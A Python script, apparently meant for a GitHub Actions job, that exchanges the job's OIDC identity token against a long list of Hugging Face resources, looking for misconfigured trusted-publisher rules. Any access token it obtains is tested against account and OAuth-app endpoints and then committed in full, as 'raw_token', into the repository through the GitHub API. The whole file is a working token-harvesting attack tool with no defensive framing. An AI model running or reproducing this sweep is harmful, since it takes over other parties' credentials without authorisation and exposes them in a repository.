import os, sys, json, time, base64, urllib.request, urllib.error
from concurrent.futures import ThreadPoolExecutor, as_completed

HF_TOKEN_URL = "https://huggingface.co/oauth/token"
AUD = "https://huggingface.co"
GH_API = "https://api.github.com"
BASELINE_SUB = "matching this OIDC token"

def get_oidc():
    url = os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"] + "&audience=" + AUD
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)["value"]

def decode_claims(tok):
    p = tok.split(".")[1]
    return json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))

def exchange(tok, resource):
    body = json.dumps({
        "grant_type": "urn:ietf:params:oauth:grant-type:token-exchange",
        "subject_token_type": "urn:ietf:params:oauth:token-type:id_token",
        "subject_token": tok,
        "resource": resource,
    }).encode()
    req = urllib.request.Request(HF_TOKEN_URL, data=body, headers={"Content-Type": "application/json"})
    last = None
    for attempt in range(6):
        try:
            with urllib.request.urlopen(req, timeout=30) as r:
                return r.status, r.read().decode()
        except urllib.error.HTTPError as e:
            b = e.read().decode()
            if e.code == 429 or e.code >= 500:
                time.sleep(2 + attempt * 4)
                last = (e.code, b)
                continue
            return e.code, b
        except Exception as e:
            last = ("ERR", str(e)[:200])
            time.sleep(1 + attempt * 2)
    return last if last else ("ERR", "retry-exhausted")

def gh_put(path, content_str, msg):
    tok = os.environ.get("GITHUB_TOKEN_INPUT") or os.environ.get("GITHUB_TOKEN")
    repo = os.environ.get("GITHUB_REPOSITORY")
    if not tok or not repo:
        print("no gh token/repo for put", path); return False
    url = f"{GH_API}/repos/{repo}/contents/{path}"
    sha = None
    try:
        req = urllib.request.Request(url, headers={"Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json"})
        with urllib.request.urlopen(req, timeout=20) as r:
            sha = json.load(r).get("sha")
    except Exception:
        pass
    data = {"message": msg, "content": base64.b64encode(content_str.encode()).decode(), "branch": "main"}
    if sha: data["sha"] = sha
    req = urllib.request.Request(url, data=json.dumps(data).encode(), method="PUT",
        headers={"Authorization": "Bearer " + tok, "Accept": "application/vnd.github+json", "Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            print("GH_PUT", path, r.status)
            return True
    except Exception as e:
        print("GH_PUT_ERR", path, e)
        return False

def is_baseline(st, body):
    if st == 200:
        return False
    return ("No trusted publisher configured for" in body and BASELINE_SUB in body)

def main():
    tok = get_oidc()
    claims = decode_claims(tok)
    print("CLAIMS", json.dumps(claims, sort_keys=True))
    print("TOKEN_LEN", len(tok))

    inp = os.environ.get("RESOURCES_INPUT", "").strip()
    if inp:
        resources = [x.strip() for x in inp.split(",") if x.strip()]
    else:
        resources = json.load(open("candidates.json"))
    print("N_RESOURCES", len(resources))

    wenv = os.environ.get("WORKERS", "").strip()
    workers = int(wenv) if wenv.isdigit() else 5
    workers = max(1, min(workers, 16))
    print("WORKERS", workers)

    results = {}
    interesting = {}
    ok = []
    counts = {}
    t0 = time.time()
    done = 0
    with ThreadPoolExecutor(max_workers=workers) as ex:
        futs = {ex.submit(exchange, tok, r): r for r in resources}
        for f in as_completed(futs):
            r = futs[f]
            try:
                st, body = f.result()
            except Exception as e:
                st, body = "ERR", str(e)[:200]
            results[r] = (st, body)
            counts[str(st)] = counts.get(str(st), 0) + 1
            if not is_baseline(st, body):
                interesting[r] = {"status": st, "body": body[:800]}
                print("HIT?", r, st, body[:500], flush=True)
            if st == 200:
                ok.append(r)
            done += 1
            if done % 100 == 0:
                print("PROGRESS", done, "/", len(resources), "elapsed", round(time.time() - t0, 1), "counts", counts, flush=True)
    print("ELAPSED", round(time.time() - t0, 1))
    print("COUNTS", counts)
    print("OK_RESOURCES", ok)

    if ok:
        out = {}
        for r in ok:
            st, body = results[r]
            try:
                j = json.loads(body)
            except Exception:
                print("PARSE_FAIL", r, body[:200]); continue
            at = j.get("access_token")
            if not at:
                print("NO_ACCESS_TOKEN", r, body[:200]); continue
            out[r] = j
            print("GOT_TOKEN", r, "token_type", j.get("token_type"), "expires_in", j.get("expires_in"), "issued_token_type", j.get("issued_token_type"), "token_prefix", (at or "")[:12], "token_len", len(at or ""))
            for path in ["/api/whoami-v2", "/api/trusted-publishers", "/api/oauth-apps"]:
                try:
                    req = urllib.request.Request("https://huggingface.co" + path, headers={"Authorization": "Bearer " + at})
                    with urllib.request.urlopen(req, timeout=25) as rr:
                        b = rr.read().decode()
                        print("VALIDATE", r, path, rr.status, b[:800])
                        out[r]["validate_" + path.replace("/", "_")] = {"status": rr.status, "body": b[:4000]}
                except urllib.error.HTTPError as e:
                    b = e.read().decode()
                    print("VALIDATE", r, path, e.code, b[:300])
                    out[r]["validate_" + path.replace("/", "_")] = {"status": e.code, "body": b[:1000]}
                except Exception as e:
                    print("VALIDATE_ERR", r, path, e)
            out[r]["raw_token"] = at
        gh_put("results_success.json", json.dumps(out, indent=1), "hf exchange success results")

    summary = {"counts": counts, "n": len(resources), "elapsed": round(time.time() - t0, 1), "interesting": interesting}
    gh_put("results_interesting.json", json.dumps(summary, indent=1), "hf exchange sweep results")
    # also compact full map so a later run can query any resource's outcome
    compact = {r: [st, b[:200]] for r, (st, b) in results.items()}
    gh_put("results_all.json", json.dumps(compact), "hf exchange full results")
    print("DONE")

if __name__ == "__main__":
    main()
